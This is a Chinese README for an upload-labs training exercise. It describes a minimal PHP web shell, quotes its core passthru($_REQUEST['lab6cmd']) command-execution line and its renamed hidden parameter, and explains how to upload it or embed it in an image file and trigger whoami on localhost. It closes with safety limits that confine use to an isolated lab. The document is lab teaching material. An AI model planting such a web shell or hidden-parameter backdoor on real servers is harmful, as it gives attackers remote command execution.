# WebShell 说明

本目录只包含一个用于 upload-labs 实验验证的最小 PHP WebShell。

## 文件

`simple-backdoor-lab6.php`

- 参数名：`lab6cmd`（由常见 WebShell 的 `cmd` 改名，用于演示“隐蔽参数”的意义）；
- 固定标识：执行命令前输出 `LAB6_WEBSHELL_OK_20261017`，便于截图证明运行的是改写版；
- 命令执行：`passthru($_REQUEST['lab6cmd'] . " 2>&1")`，把 stderr 合并进回显，适配 Windows 环境；
- 去掉了原版 `simple-backdoor.php` 中的目录切换参数和 HTML 说明，保留最小实现。

## 使用方式（仅限隔离靶场）

1. 在 upload-labs 的某一关上传该文件（或把它嵌入图片马，再通过文件包含触发）；
2. 浏览器访问上传后的路径，例如：

   ```text
   http://localhost/upload/simple-backdoor-lab6.php?lab6cmd=whoami
   ```

3. 预期输出：

   ```text
   LAB6_WEBSHELL_OK_20261017
   <当前 Windows 用户>
   ```

## 安全边界

- 该文件仅用于本人本地 `localhost` 的 upload-labs 靶场；
- 不得上传到任何真实网站、生产服务器或第三方主机；
- 实验结束后应删除上传目录中的 WebShell 与图片马；
- WebShell 属于高风险双用途代码，仅限授权教学与防御研究。
